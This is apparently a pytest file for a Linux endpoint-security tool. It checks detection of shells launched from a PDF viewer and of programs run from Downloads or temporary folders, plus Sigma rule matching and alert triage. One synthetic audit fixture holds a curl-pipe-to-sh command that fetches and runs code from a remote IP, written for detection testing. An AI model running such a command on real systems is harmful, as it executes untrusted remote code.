"""v4.27: behaviour monitor (shell from a content application, program run from Downloads or a temporary folder)."""
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from linux import cybershield_linux as cs  # noqa: E402


def hx(s):
    return s.replace(" ", "\0").encode().hex().upper()


def ex(t, serial, pid, ppid, comm, exe, title, ses=3):
    return [f'type=SYSCALL msg=audit({t}.100:{serial}): arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=0 items=2 '
            f'ppid={ppid} pid={pid} auid=1000 uid=1000 gid=1000 euid=1000 suid=1000 fsuid=1000 egid=1000 sgid=1000 fsgid=1000 '
            f'tty=pts1 ses={ses} comm="{comm}" exe="{exe}" subj=unconfined key="cs_exec"',
            f"type=PROCTITLE msg=audit({t}.100:{serial}): proctitle={hx(title)}"]


def feed(lin, lines):
    done = []
    for line in lines:
        pid = lin.observe(line)
        if pid:
            done.append(pid)
    return done


def test_shell_from_document_viewer(tmp_path):
    lin = cs.ProcessLineage(proc=str(tmp_path))
    lines = ex(1796825000, 1, 8790, 2000, "xreader", "/usr/bin/xreader", "xreader /home/mint/Downloads/invoice.pdf")
    lines += ex(1796825013, 2, 8812, 8790, "sh", "/usr/bin/dash", "sh -c curl -s http://198.51.100.23/p | sh")
    assert feed(lin, lines) == [8790, 8812]
    out = cs.behaviour_events(lin, 8812, proc=str(tmp_path), host="oem")
    assert len(out) == 1 and "SHELL_FROM_CONTENT_APP app=xreader" in out[0] and 'cmd="sh -c curl -s http://198.51.100.23/p   sh"' in out[0]
    rule = next(r for r in cs.load_sigma_rules("linux") if r["id"] == "cs-lin-036")
    assert cs.rule_matches(rule, out[0], cs.BEHAVIOUR_LOG)
    # xdg-open, a packaged helper script started through sh, is not reported
    lines = ex(1796825020, 3, 8820, 8790, "xdg-open", "/usr/bin/dash", "/bin/sh /usr/bin/xdg-open https://example.org")
    feed(lin, lines)
    assert cs.behaviour_events(lin, 8820, proc=str(tmp_path), host="oem") == []


def test_program_run_from_downloads_or_tmp(tmp_path):
    home = tmp_path / "home" / "mint" / "Downloads"
    home.mkdir(parents=True)
    lin = cs.ProcessLineage(proc=str(tmp_path))
    feed(lin, ex(1796825100, 10, 7100, 7050, "bash", "/usr/bin/bash", "bash"))
    feed(lin, ex(1796825110, 11, 7310, 7100, "updater", "/tmp/.x/updater", "/tmp/.x/updater"))
    out = cs.behaviour_events(lin, 7310, proc=str(tmp_path), host="oem")
    assert len(out) == 1 and 'EXEC_FROM_DOWNLOAD path="/tmp/.x/updater" where=temporary' in out[0]
    rule = next(r for r in cs.load_sigma_rules("linux") if r["id"] == "cs-lin-037")
    assert cs.rule_matches(rule, out[0], cs.BEHAVIOUR_LOG)
    # scripts run by an interpreter: judged by the script, and in Downloads only when recent
    script = "/home/mint/Downloads/tool.py"
    feed(lin, ex(1796825120, 12, 7320, 7100, "python3", "/usr/bin/python3.12", f"python3 {script}"))
    assert cs.behaviour_events(lin, 7320, proc=str(tmp_path), host="oem") == []          # not on this disk: age unknown
    assert cs.DOWNLOAD_DIRS.match(script) and not cs.DOWNLOAD_DIRS.match("/usr/bin/python3")
    feed(lin, ex(1796825130, 13, 7330, 7100, "ls", "/usr/bin/ls", "ls -la"))
    assert cs.behaviour_events(lin, 7330, proc=str(tmp_path), host="oem") == []


def test_behaviour_lines_are_written_and_replayed(tmp_path):
    p = tmp_path / "behaviour.log"
    cs.write_behaviour(["a", "b"], str(p))
    assert p.read_text() == "a\nb\n" and oct(os.stat(p).st_mode & 0o777) == "0o640"
    logs = [{"source": cs.AUDIT_LOG, "line": l} for l in
            ex(1796825000, 1, 8790, 2000, "xreader", "/usr/bin/xreader", "xreader x.pdf")
            + ex(1796825013, 2, 8812, 8790, "sh", "/usr/bin/dash", "sh -c id")]
    dets = cs.replay(logs)
    assert [d["id"] for d in dets] == ["cs-lin-036"] and dets[0]["time"] == "2026-12-09T14:03:33Z"


def test_false_positive_hint_is_filled_from_the_alert(tmp_path, monkeypatch):
    monkeypatch.setattr(os, "geteuid", lambda: 0)
    os.makedirs(tmp_path / "v")
    cfg = {"vault_log": str(tmp_path / "v" / "a.log")}
    cs.process_alert(cfg, {"id": "cs-lin-014", "cvss": 7.2, "severity": "HIGH", "title": "Cron Job Created or Modified",
                           "details": "cybershield-fim: CREATED category=cron path=/etc/cron.d/backup-nas size=-->40"})
    ok, msg = cs.triage_alert(cfg, "1", "close", "fp", "NAS backup job installed by IT")
    assert ok and "--match /etc/cron.d/backup-nas --reason 'NAS backup job installed by IT' --days 30" in msg
